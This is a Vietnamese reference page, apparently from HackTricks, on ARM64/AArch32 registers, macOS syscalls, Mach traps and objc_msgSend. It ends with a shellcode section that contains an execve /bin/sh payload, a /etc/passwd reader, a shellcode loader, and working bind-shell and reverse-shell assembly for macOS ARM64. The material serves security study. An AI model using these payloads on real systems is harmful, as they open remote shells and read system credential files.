Các chương trình 64 bit **có đặc quyền** có thể lập lịch **thực thi các chương trình 32 bit** bằng cách thực hiện chuyển mức ngoại lệ xuống mức 32 bit có đặc quyền thấp hơn.\
Lưu ý rằng quá trình chuyển từ 64 bit sang 32 bit diễn ra khi mức ngoại lệ giảm xuống (ví dụ: một chương trình 64 bit ở EL1 kích hoạt một chương trình ở EL0). Việc này được thực hiện bằng cách đặt **bit 4 của** thanh ghi đặc biệt **`SPSR_ELx`** **thành 1** khi luồng tiến trình `AArch32` đã sẵn sàng được thực thi; phần còn lại của `SPSR_ELx` lưu CPSR của các chương trình **`AArch32`** . Sau đó, tiến trình có đặc quyền gọi lệnh **`ERET`** để bộ xử lý chuyển sang **`AArch32`** , vào A32 hoặc T32 tùy thuộc vào CPSR.

Quá trình **`interworking`** diễn ra bằng cách sử dụng các bit J và T của CPSR. `J=0` và `T=0` có nghĩa là **`A32`** , còn `J=0` và `T=1` có nghĩa là **T32**. Về cơ bản, điều này có nghĩa là đặt **bit thấp nhất thành 1** để cho biết tập lệnh là T32.\
Bit này được đặt trong **các lệnh nhánh chuyển đổi tập lệnh,** nhưng cũng có thể được đặt trực tiếp bằng các lệnh khác khi PC được chọn làm thanh ghi đích. Ví dụ:

Một ví dụ khác:

```armasm
_start:
.code 32                ; Begin using A32
    add r4, pc, #1      ; Here PC is already pointing to "mov r0, #0"
    bx r4               ; Swap to T32 mode: Jump to "mov r0, #0" + 1 (so T32)

.code 16:
    mov r0, #0
    mov r0, #8
```

### <span class="translation-source-anchor" id="registers"></span>Các thanh ghi

Có 16 thanh ghi 32 bit (r0-r15). **Từ r0 đến r14** , chúng có thể được dùng cho **bất kỳ thao tác nào**, tuy nhiên một số thanh ghi thường được dành riêng:

- **`r15`**: Bộ đếm chương trình (luôn luôn). Chứa địa chỉ của lệnh tiếp theo. Trong A32 là địa chỉ hiện tại + 8, còn trong T32 là địa chỉ hiện tại + 4.
- **`r11`**: Con trỏ khung
- **`r12`**: Thanh ghi gọi nội thủ tục
- **`r13`**: Con trỏ ngăn xếp (Lưu ý ngăn xếp luôn được căn chỉnh theo 16 byte)
- **`r14`**: Thanh ghi liên kết

Ngoài ra, các thanh ghi được sao lưu trong **`banked registries`**. Đây là những vùng lưu trữ giá trị của các thanh ghi, cho phép **chuyển đổi ngữ cảnh nhanh** khi xử lý ngoại lệ và các thao tác đặc quyền, tránh phải lưu và khôi phục thủ công các thanh ghi mỗi lần.\
Việc này được thực hiện bằng cách **lưu trạng thái bộ xử lý từ `CPSR` vào `SPSR`** của chế độ bộ xử lý mà ngoại lệ được chuyển đến. Khi trở về sau ngoại lệ, **`CPSR`** được khôi phục từ **`SPSR`**.

### <span class="translation-source-anchor" id="cpsr---current-program-status-register"></span>CPSR - Thanh ghi trạng thái chương trình hiện tại

Trong AArch32, CPSR hoạt động tương tự **`PSTATE`** trong AArch64 và cũng được lưu vào **`SPSR_ELx`** khi xảy ra ngoại lệ để khôi phục quá trình thực thi sau đó:

<figure><img src="../../../images/image (1197).png" alt=""><figcaption></figcaption></figure>

Các trường được chia thành một số nhóm:

- Thanh ghi trạng thái chương trình ứng dụng (APSR): Các cờ số học và có thể truy cập từ EL0
- Các thanh ghi trạng thái thực thi: Hành vi của tiến trình (do hệ điều hành quản lý).

#### <span class="translation-source-anchor" id="application-program-status-register-apsr"></span>Thanh ghi trạng thái chương trình ứng dụng (APSR)

- Các cờ **`N`**, **`Z`**, **`C`**, **`V`** (giống như trong AArch64)
- Cờ **`Q`** : Cờ này được đặt thành 1 bất cứ khi nào xảy ra **bão hòa số nguyên** trong quá trình thực thi một lệnh số học bão hòa chuyên dụng. Sau khi được đặt thành **`1`**, cờ sẽ giữ nguyên giá trị cho đến khi được đặt về 0 theo cách thủ công. Ngoài ra, không có lệnh nào kiểm tra giá trị của cờ này một cách ngầm định; phải đọc giá trị đó theo cách thủ công.
- Các cờ **`GE`** (Lớn hơn hoặc bằng): Được dùng trong các thao tác SIMD (một lệnh, nhiều dữ liệu), chẳng hạn như “cộng song song” và “trừ song song”. Các thao tác này cho phép xử lý nhiều điểm dữ liệu trong một lệnh.

  Ví dụ, lệnh **`UADD8`** **cộng song song bốn cặp byte** (từ hai toán hạng 32 bit) rồi lưu kết quả vào một thanh ghi 32 bit. Sau đó, lệnh **đặt các cờ `GE` trong `APSR`** dựa trên các kết quả này. Mỗi cờ GE tương ứng với một phép cộng byte, cho biết phép cộng của cặp byte đó có **bị tràn** hay không.

  Lệnh **`SEL`** dùng các cờ GE này để thực hiện các hành động có điều kiện.

#### <span class="translation-source-anchor" id="execution-state-registers"></span>Các thanh ghi trạng thái thực thi

- Các bit **`J`** và **`T`** : **`J`** phải bằng 0 và nếu **`T`** bằng 0 thì sử dụng tập lệnh A32; nếu bằng 1 thì sử dụng T32.
- **Thanh ghi trạng thái khối IT** (`ITSTATE`): Đây là các bit từ 10–15 và 25–26. Chúng lưu các điều kiện cho những lệnh bên trong một nhóm có tiền tố **`IT`** .
- Bit **`E`** : Cho biết **thứ tự byte**.
- **Các bit chế độ và mặt nạ ngoại lệ** (0–4): Chúng xác định trạng thái thực thi hiện tại. Bit **thứ 5** cho biết chương trình chạy ở chế độ 32 bit (giá trị 1) hay 64 bit (giá trị 0). 4 bit còn lại biểu thị **chế độ ngoại lệ hiện đang được sử dụng** (khi ngoại lệ xảy ra và đang được xử lý). Giá trị được đặt **cho biết mức ưu tiên hiện tại** trong trường hợp một ngoại lệ khác được kích hoạt khi ngoại lệ này đang được xử lý.

<figure><img src="../../../images/image (1200).png" alt=""><figcaption></figcaption></figure>

- **`AIF`**: Có thể vô hiệu hóa một số ngoại lệ bằng các bit **`A`**, `I`, `F`. Nếu **`A`** bằng 1, điều đó có nghĩa là các **lỗi hủy không đồng bộ** sẽ được kích hoạt. Bit **`I`** cấu hình việc phản hồi các **yêu cầu ngắt** từ phần cứng bên ngoài (IRQ). Còn bit F liên quan đến **yêu cầu ngắt nhanh** (FIR).

## macOS

### <span class="translation-source-anchor" id="bsd-syscalls"></span>Lời gọi hệ thống BSD

Xem [**syscalls.master**](https://opensource.apple.com/source/xnu/xnu-1504.3.12/bsd/kern/syscalls.master) hoặc chạy `cat /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/include/sys/syscall.h`. Lời gọi hệ thống BSD sẽ có **x16 > 0**.

### <span class="translation-source-anchor" id="mach-traps"></span>Mach Trap

Trong [**syscall_sw.c**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/kern/syscall_sw.c.auto.html), hãy xem `mach_trap_table`, còn trong [**mach_traps.h**](https://opensource.apple.com/source/xnu/xnu-3789.1.32/osfmk/mach/mach_traps.h), hãy xem các nguyên mẫu hàm. Số lượng Mach trap tối đa là `MACH_TRAP_TABLE_COUNT` = 128. Mach trap có **x16 < 0**, vì vậy bạn cần gọi các số trong danh sách trước đó với dấu **trừ**: **`_kernelrpc_mach_vm_allocate_trap`** là **`-10`**.

Bạn cũng có thể kiểm tra **`libsystem_kernel.dylib`** bằng trình dịch ngược để tìm cách gọi các lời gọi hệ thống này (và BSD):

```bash
# macOS
dyldex -e libsystem_kernel.dylib /System/Volumes/Preboot/Cryptexes/OS/System/Library/dyld/dyld_shared_cache_arm64e

# iOS
dyldex -e libsystem_kernel.dylib /System/Library/Caches/com.apple.dyld/dyld_shared_cache_arm64
```

Lưu ý rằng **Ida** và **Ghidra** cũng có thể dịch ngược **các dylib cụ thể** từ bộ nhớ đệm chỉ bằng cách truyền bộ nhớ đệm vào.

> [!TIP]
> Đôi khi, xem mã **đã dịch ngược** từ **`libsystem_kernel.dylib`** sẽ **dễ hơn** so với xem **mã nguồn** , vì mã của một số lời gọi hệ thống (BSD và Mach) được tạo bằng tập lệnh (xem các chú thích trong mã nguồn), trong khi trong dylib, bạn có thể tìm thấy những gì đang được gọi.

### <span class="translation-source-anchor" id="machdep-calls"></span>các lời gọi machdep

XNU hỗ trợ một loại lời gọi khác gọi là lời gọi phụ thuộc vào máy. Số hiệu của các lời gọi này phụ thuộc vào kiến trúc; cả các lời gọi lẫn số hiệu đều không được đảm bảo sẽ giữ nguyên.

### <span class="translation-source-anchor" id="comm-page"></span>trang comm

Đây là trang bộ nhớ do kernel sở hữu, được ánh xạ vào không gian địa chỉ của mọi tiến trình người dùng. Trang này nhằm giúp chuyển từ chế độ người dùng sang không gian kernel nhanh hơn so với việc dùng syscall cho các dịch vụ kernel được sử dụng thường xuyên đến mức việc chuyển đổi này sẽ rất kém hiệu quả.

Ví dụ, lời gọi `gettimeofdate` đọc trực tiếp giá trị `timeval` từ trang comm.

### objc_msgSend

Hàm này thường gặp trong các tệp nhị phân Objective-C và Swift vì nó gửi một thông điệp đến một đối tượng Objective-C.

Tham số ([xem thêm trong tài liệu](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)):<sup>[[4]](#references)</sup>

- x0: self -> Con trỏ đến thực thể
- x1: op -> Bộ chọn của phương thức
- x2... -> Các đối số còn lại của phương thức được gọi

Vì vậy, nếu đặt điểm dừng trước lệnh nhánh đến hàm này, bạn có thể dễ dàng tìm ra trong lldb lời gọi nào được thực hiện (trong ví dụ này, đối tượng gọi một đối tượng từ `NSConcreteTask`, đối tượng này sẽ chạy một lệnh):

```bash
# Right in the line were objc_msgSend will be called
(lldb) po $x0
<NSConcreteTask: 0x1052308e0>

(lldb) x/s $x1
0x1736d3a6e: "launch"

(lldb) po [$x0 launchPath]
/bin/sh

(lldb) po [$x0 arguments]
<__NSArrayI 0x1736801e0>(
-c,
whoami
)
```

> [!TIP]
> Có thể ghi nhật ký thời điểm hàm này được gọi vào một tệp như `/tmp/msgSends-pid` bằng cách đặt biến môi trường **`NSObjCMessageLoggingEnabled=1`** .
>
> Ngoài ra, bằng cách đặt **`OBJC_HELP=1`** rồi gọi bất kỳ tệp nhị phân nào, bạn có thể xem các biến môi trường khác dùng để **ghi nhật ký** khi một số thao tác Objc-C nhất định xảy ra.

Khi hàm này được gọi, cần tìm phương thức được gọi của thực thể đã chỉ định; để làm việc này, hệ thống thực hiện các bước tìm kiếm sau:

- Thử tra cứu bộ nhớ đệm theo hướng lạc quan:
  - Nếu thành công thì xong
- Lấy runtimeLock (đọc)
  - Nếu (realize && !cls->realized) thì thực thể hóa lớp
  - Nếu (initialize && !cls->initialized) thì khởi tạo lớp
- Thử bộ nhớ đệm riêng của lớp:
  - Nếu thành công thì xong
- Thử danh sách phương thức của lớp:
  - Nếu tìm thấy, điền vào bộ nhớ đệm rồi xong
- Thử bộ nhớ đệm của lớp cha:
  - Nếu thành công thì xong
- Thử danh sách phương thức của lớp cha:
  - Nếu tìm thấy, điền vào bộ nhớ đệm rồi xong
- Nếu có (resolver), thử phương thức resolver rồi lặp lại từ bước tra cứu lớp
- Nếu vẫn đến đây (= mọi cách khác đều thất bại), thử forwarder

### <span class="translation-source-anchor" id="shellcodes"></span>Mã shell

Để biên dịch:

```bash
as -o shell.o shell.s
ld -o shell shell.o -macosx_version_min 13.0 -lSystem -L /Library/Developer/CommandLineTools/SDKs/MacOSX.sdk/usr/lib

# You could also use this
ld -o shell shell.o -syslibroot $(xcrun -sdk macosx --show-sdk-path) -lSystem
```

Để trích xuất các byte:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/b729f716aaf24cbc8109e0d94681ccb84c0b0c9e/helper/extract.sh
for c in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n '\\x'$c
done
```

Với macOS mới hơn:

```bash
# Code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/fc0742e9ebaf67c6a50f4c38d59459596e0a6c5d/helper/extract.sh
for s in $(objdump -d "s.o" | grep -E '[0-9a-f]+:' | cut -f 1 | cut -d : -f 2) ; do
    echo -n $s | awk '{for (i = 7; i > 0; i -= 2) {printf "\\x" substr($0, i, 2)}}'
done
```

<details>

<summary>Mã C để kiểm tra mã shell</summary>

```c
// code from https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/helper/loader.c
// gcc loader.c -o loader
#include <stdio.h>
#include <sys/mman.h>
#include <string.h>
#include <stdlib.h>

int (*sc)();

char shellcode[] = "<INSERT SHELLCODE HERE>";

int main(int argc, char **argv) {
    printf("[>] Shellcode Length: %zd Bytes\n", strlen(shellcode));

    void *ptr = mmap(0, 0x1000, PROT_WRITE | PROT_READ, MAP_ANON | MAP_PRIVATE | MAP_JIT, -1, 0);

    if (ptr == MAP_FAILED) {
        perror("mmap");
        exit(-1);
    }
    printf("[+] SUCCESS: mmap\n");
    printf("    |-> Return = %p\n", ptr);

    void *dst = memcpy(ptr, shellcode, sizeof(shellcode));
    printf("[+] SUCCESS: memcpy\n");
    printf("    |-> Return = %p\n", dst);

    int status = mprotect(ptr, 0x1000, PROT_EXEC | PROT_READ);

    if (status == -1) {
        perror("mprotect");
        exit(-1);
    }
    printf("[+] SUCCESS: mprotect\n");
    printf("    |-> Return = %d\n", status);

    printf("[>] Trying to execute shellcode...\n");

    sc = ptr;
    sc();

    return 0;
}
```

</details>

#### <span class="translation-source-anchor" id="shell"></span>Vỏ trình bao

Lấy từ [**đây**](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s) và được giải thích.<sup>[[1]](#references)</sup>

{{#tabs}}
{{#tab name="with adr"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}

{{#tab name="with stack"}}

```armasm
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    ; We are going to build the string "/bin/sh" and place it on the stack.

    mov  x1, #0x622F  ; Move the lower half of "/bi" into x1. 0x62 = 'b', 0x2F = '/'.
    movk x1, #0x6E69, lsl #16 ; Move the next half of "/bin" into x1, shifted left by 16. 0x6E = 'n', 0x69 = 'i'.
    movk x1, #0x732F, lsl #32 ; Move the first half of "/sh" into x1, shifted left by 32. 0x73 = 's', 0x2F = '/'.
    movk x1, #0x68, lsl #48   ; Move the last part of "/sh" into x1, shifted left by 48. 0x68 = 'h'.

    str  x1, [sp, #-8] ; Store the value of x1 (the "/bin/sh" string) at the location `sp - 8`.

    ; Prepare arguments for the execve syscall.

    mov  x1, #8       ; Set x1 to 8.
    sub  x0, sp, x1   ; Subtract x1 (8) from the stack pointer (sp) and store the result in x0. This is the address of "/bin/sh" string on the stack.
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.

    ; Make the syscall.

    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

```

{{#endtab}}

{{#tab name="with adr for linux"}}

```armasm
; From https://8ksec.io/arm64-reversing-and-exploitation-part-5-writing-shellcode-8ksec-blogs/
.section __TEXT,__text ; This directive tells the assembler to place the following code in the __text section of the __TEXT segment.
.global _main         ; This makes the _main label globally visible, so that the linker can find it as the entry point of the program.
.align 2              ; This directive tells the assembler to align the start of the _main function to the next 4-byte boundary (2^2 = 4).

_main:
    adr  x0, sh_path  ; This is the address of "/bin/sh".
    mov  x1, xzr      ; Clear x1, because we need to pass NULL as the second argument to execve.
    mov  x2, xzr      ; Clear x2, because we need to pass NULL as the third argument to execve.
    mov  x16, #59     ; Move the execve syscall number (59) into x16.
    svc  #0x1337      ; Make the syscall. The number 0x1337 doesn't actually matter, because the svc instruction always triggers a supervisor call, and the exact action is determined by the value in x16.

sh_path: .asciz "/bin/sh"
```

{{#endtab}}
{{#endtabs}}

#### <span class="translation-source-anchor" id="read-with-cat"></span>Đọc bằng cat

Ví dụ này gọi `execve("/bin/cat", ["/bin/cat", "/etc/passwd"], NULL)`. Thanh ghi `x1` trỏ đến vectơ đối số kết thúc bằng null, chứa các con trỏ đến hai chuỗi.

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the execve syscall
    sub sp, sp, #48        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, cat_path
    str x0, [x1]           ; Store the address of "/bin/cat" as the first argument
    adr x0, passwd_path    ; Get the address of "/etc/passwd"
    str x0, [x1, #8]       ; Store the address of "/etc/passwd" as the second argument
    str xzr, [x1, #16]     ; Store NULL as the third argument (end of arguments)

    adr x0, cat_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


cat_path: .asciz "/bin/cat"
.align 2
passwd_path: .asciz "/etc/passwd"
```

#### <span class="translation-source-anchor" id="invoke-command-with-sh-from-a-fork-so-the-main-process-is-not-killed"></span>Gọi lệnh bằng sh từ một tiến trình fork để tiến trình chính không bị kết thúc

```armasm
.section __TEXT,__text     ; Begin a new section of type __TEXT and name __text
.global _main              ; Declare a global symbol _main
.align 2                   ; Align the beginning of the following code to a 4-byte boundary

_main:
    ; Prepare the arguments for the fork syscall
    mov x16, #2            ; Load the syscall number for fork (2) into x8
    svc 0                  ; Make the syscall
    cmp x1, #0             ; In macOS, if x1 == 0, it's parent process, https://opensource.apple.com/source/xnu/xnu-7195.81.3/libsyscall/custom/__fork.s.auto.html
    beq _loop              ; If not child process, loop

    ; Prepare the arguments for the execve syscall

    sub sp, sp, #64        ; Allocate space on the stack
    mov x1, sp             ; x1 will hold the address of the argument array
    adr x0, sh_path
    str x0, [x1]           ; Store the address of "/bin/sh" as the first argument
    adr x0, sh_c_option    ; Get the address of "-c"
    str x0, [x1, #8]       ; Store the address of "-c" as the second argument
    adr x0, touch_command  ; Get the address of "touch /tmp/lalala"
    str x0, [x1, #16]      ; Store the address of "touch /tmp/lalala" as the third argument
    str xzr, [x1, #24]     ; Store NULL as the fourth argument (end of arguments)

    adr x0, sh_path
    mov x2, xzr            ; Clear x2 to hold NULL (no environment variables)
    mov x16, #59           ; Load the syscall number for execve (59) into x8
    svc 0                  ; Make the syscall


_exit:
    mov x16, #1            ; Load the syscall number for exit (1) into x8
    mov x0, #0             ; Set exit status code to 0
    svc 0                  ; Make the syscall

_loop: b _loop

sh_path: .asciz "/bin/sh"
.align 2
sh_c_option: .asciz "-c"
.align 2
touch_command: .asciz "touch /tmp/lalala"
```

#### <span class="translation-source-anchor" id="bind-shell"></span>Shell liên kết

Shell liên kết từ [https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s) trên **cổng 4444**<sup>[[2]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_bind:
    /*
     * bind(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 0.0.0.0 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #104
    svc  #0x1337

call_listen:
    // listen(s, 2)
    mvn  x0, x3
    lsr  x1, x2, #3
    mov  x16, #106
    svc  #0x1337

call_accept:
    // c = accept(s, 0, 0)
    mvn  x0, x3
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #30
    svc  #0x1337

    mvn  x3, x0
    lsr  x2, x16, #4
    lsl  x2, x2, #2

call_dup:
    // dup(c, 2) -> dup(c, 1) -> dup(c, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

#### <span class="translation-source-anchor" id="reverse-shell"></span>Shell ngược

Từ [https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s), tạo shell ngược đến **127.0.0.1:4444**<sup>[[3]](#references)</sup>

```armasm
.section __TEXT,__text
.global _main
.align 2
_main:
call_socket:
    // s = socket(AF_INET = 2, SOCK_STREAM = 1, 0)
    mov  x16, #97
    lsr  x1, x16, #6
    lsl  x0, x1, #1
    mov  x2, xzr
    svc  #0x1337

    // save s
    mvn  x3, x0

call_connect:
    /*
     * connect(s, &sockaddr, 0x10)
     *
     * struct sockaddr_in {
     *     __uint8_t       sin_len;     // sizeof(struct sockaddr_in) = 0x10
     *     sa_family_t     sin_family;  // AF_INET = 2
     *     in_port_t       sin_port;    // 4444 = 0x115C
     *     struct  in_addr sin_addr;    // 127.0.0.1 (4 bytes)
     *     char            sin_zero[8]; // Don't care
     * };
     */
    mov  x1, #0x0210
    movk x1, #0x5C11, lsl #16
    movk x1, #0x007F, lsl #32
    movk x1, #0x0100, lsl #48
    str  x1, [sp, #-8]
    mov  x2, #8
    sub  x1, sp, x2
    mov  x2, #16
    mov  x16, #98
    svc  #0x1337

    lsr  x2, x2, #2

call_dup:
    // dup(s, 2) -> dup(s, 1) -> dup(s, 0)
    mvn  x0, x3
    lsr  x2, x2, #1
    mov  x1, x2
    mov  x16, #90
    svc  #0x1337
    mov  x10, xzr
    cmp  x10, x2
    bne  call_dup

call_execve:
    // execve("/bin/sh", 0, 0)
    mov  x1, #0x622F
    movk x1, #0x6E69, lsl #16
    movk x1, #0x732F, lsl #32
    movk x1, #0x68, lsl #48
    str  x1, [sp, #-8]
    mov	 x1, #8
    sub  x0, sp, x1
    mov  x1, xzr
    mov  x2, xzr
    mov  x16, #59
    svc  #0x1337
```

## <span class="translation-source-anchor" id="references"></span>Tài liệu tham khảo

- [1] [daem0nc0re/macOS_ARM64_Shellcode - shell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/shell.s)
- [2] [daem0nc0re/macOS_ARM64_Shellcode - bindshell.s](https://raw.githubusercontent.com/daem0nc0re/macOS_ARM64_Shellcode/master/bindshell.s)
- [3] [daem0nc0re/macOS_ARM64_Shellcode - reverseshell.s](https://github.com/daem0nc0re/macOS_ARM64_Shellcode/blob/master/reverseshell.s)
- [4] [Apple Developer - 712 Gửi thông điệp ObjC](https://developer.apple.com/documentation/objectivec/1456712-objc_msgsend)
- [5] [Arm - Sổ tay tham chiếu kiến trúc Arm dành cho kiến trúc A-profile](https://developer.arm.com/documentation/ddi0487/latest)
- [6] [Bảo mật nền tảng Apple - Tính toàn vẹn của hệ điều hành](https://support.apple.com/guide/security/sec8b776536b/web)

{{#include ../../../banners/hacktricks-training.md}}
